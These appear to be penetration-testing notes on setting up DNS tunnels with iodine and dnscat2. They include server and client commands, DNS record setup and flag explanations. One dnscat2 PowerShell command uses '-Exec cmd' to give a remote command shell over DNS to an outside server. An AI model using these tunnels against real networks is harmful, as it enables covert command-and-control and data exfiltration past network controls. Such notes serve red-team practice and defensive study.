# DNS tunneling

<http://beta.ivc.no/wiki/index.php/DNS_Tunneling>

# dnscat2

Server:

```
dnscat2-server tunnel.com
```

Client (domain):  
Assuming you have an authoritative DNS server, you can run the client anywhere with the following (--secret is optional):

```
./dnscat --secret=d3d2f452f24afe4b362df248e2906c1d tunnel.com
```

Client (without domain):  
To talk directly to the server without a domain name, run:

```
./dnscat --dns server=x.x.x.x,port=53 --secret=d3d2f452f24afe4b362df248e2906c1d
```

# Iodine

<https://code.kryo.se/iodine/>  
1. Server:

```
iodined -u nobody -P 'tr913sad@#' -f 10.0.0.1 ns1.cybercooldomain.com
```

2. Client:

```
iodine -P 'tr913sad@#' ns1.cyebrcooldomain.com -T CNAME -r -f
```

3. SSH proxy to encrypt our traffic:

```
ssh user@10.0.0.1 -D10.0.0.2:1234 -N -C
```

4. Change browser proxy to use \*socks host 10.0.0.2, port 1234\*

# DNS Tunnelling

Tools such as iodine ([http://code.kryo.se/iodine/](http://code.kryo.se/iodine/%22%20%5Ct%20%22_blank)) and dnscat2 (<https://github.com/iagox86/dnscat2> and <https://github.com/lukebaggett/dnscat2-powershell>) can be used for DNS tunnelling.

Note: Local administrative privileges (Administrator on Windows or root on Linux) are required on the hosts (server and client) to establish a DNS Tunnel using Iodine. However, dnscat2 does not require local administrative privileges on the client.

# Iodine

Install using the following command on Ubuntu

`apt` `install` `iodine`

Create DNS records

| Hostname | DNS Record Type | Value |
| --- | --- | --- |
| dnst.xn--cm-5ja.co | NS | [dnshost.xn--cm-5ja.co](http://dnshost.xn--cm-5ja.co) |
| dnshost.xn--cm-5ja.co | A | 54.252.179.18 |

The following command was used to start the DNS Tunnel Server: (Use <http://code.kryo.se/iodine/check-it/> to check if the server is running correctly)

`sudo` `iodined -f -c -P <password> 192.168.99.1 dnst.xn--cm-5ja.co`

Parameters:

| Parameter | Description |
| --- | --- |
| -f | Keep running in foreground. |
| -c | Disable checking the client IP address on all incoming requests. By default, requests originating from non-matching IP addresses will be rejected, however this will cause problems when requests are routed via a cluster of DNS servers. |
| -P password | Use 'password' to authenticate. If not used, stdin will be used as input. Only the first 32 characters will be used. |
| 192.168.99.1 | Tunnel IP |
| [dnst.xn--cm-5ja.co](http://dnst.xn--cm-5ja.co) | Top Domain |

The following command was used to connect the client (Kali VM) to the DNS Tunnel server:

`sudo` `.``/iodine` `-f -I1 -4 -T TXT -r dnst.xn--cm-5ja.co`

Parameters:

| Parameter | Description |
| --- | --- |
| -f | Keep running in foreground. |
| -l interval | Maximum interval between requests (pings) so that intermediate DNS servers will not time out. Default is 4 in lazy mode, which will work fine in most cases. When too many SERVFAIL errors occur, iodine will automatically reduce this to 1. To get absolute minimum DNS traffic, increase well above 4, but not so high that SERVFAIL errors start to occur. There are some DNS relays with very small timeouts, notably [dnsadvantage.com](http://dnsadvantage.com) (ultradns), that will give SERVFAIL errors even with -I1; data will still get trough, and these errors can be ignored.  Maxi- mum useful value is 59, since iodined will close a client's connection after 60 seconds of inactivity. |
| -4 | Force IPv4 DNS queries |
| -r | Skip raw UDP mode. If not used, iodine will try getting the public IP address of the iodined host and test if it is reach-able directly. If it is, traffic will be sent to the server instead of the DNS relay. |
| -T dnstype | DNS request type override.  By default, autodetection will probe for working DNS request types, and will select the request type that is expected to provide the most bandwidth. However, it may turn out that a DNS relay imposes limits that skew the picture, which may lead to an "unexpected" DNS request type providing more bandwidth. In that case, use this option to override the autodetection. In (expected) decreasing band- width order, the supported DNS request types are: NULL, PRI- VATE, TXT, SRV, MX, CNAME and A (returning CNAME). Note that SRV, MX and A may/will cause additional lookups by "smart" caching nameservers to get an actual IP address, which may either slow down or fail completely. The PRIVATE type uses value 65399 (in the 'private use' range) and requires servers implementing RFC 3597. |
| [dnst.xn--cm-5ja.co](http://dnst.xn--cm-5ja.co) | Top Domain |

Once a tunnel is established, you can directly interact with the client from the server or vice versa

![](c951bc07cec0f69a527e6d9ab6c8403c24c874cfbca0fe98265e4c05adc3cbcf)

Source: <http://calebmadrigal.com/dns-tunneling-with-iodine/>

## dnscat2

Install the server using the following commands:

|  |
| --- |
| `git clone https:``//github``.com``/iagox86/dnscat2/` `sudo` `apt` `install` `ruby ruby-dev` `cd` `dnscat2``/server/` `gem` `install` `bundler` `bundle` `install` |

The following DNS records are required: (Eurodns was used since iwantmyname does not allow setting of NS record for a subdomain)

| Hostname | DNS Record Type | Value |
| --- | --- | --- |
| [dnst.xn--cm-5ja.co](http://dnst.xn--cm-5ja.co) | NS | [dnshost.xn--cm-5ja.co](http://dnshost.xn--cm-5ja.co) |
| [dnshost.xn--cm-5ja.co](http://dnshost.xn--cm-5ja.co) | A | 54.252.179.18 |

The following command was used to start the DNS Tunnel Server:

|  |
| --- |
| `sudo` `ruby dnscat2.rb dnst.xn--cm-5ja.co` |

![](2dc600aacb585f43b87eb965c663d45a6b7d7faf30fea630f551d8c008e07c0e)

The following command was used to connect the client (Windows) to the DNS Tunnel server:

|  |
| --- |
| `Import``-Module` `dnscat2.ps1` `Start-Dnscat2` `-Domain` `dnst.xn-``-cm``-5ja.co` `-LookupTypes` `TXT` `-Exec` `cmd` |

After a DNS Tunnel has been established:

![](3bac764d3578e207bd1133bff16976eb0246151487dd621ae8f89e9ae898df2d)

![](59925ac4b6f509b6d1705ffec029f2c066ba7348915221e60a3dc7b109f3b040)

![](b511f7b5b32f51b879c9e883db465e9325028cc15d677edf404e1b559858abfa)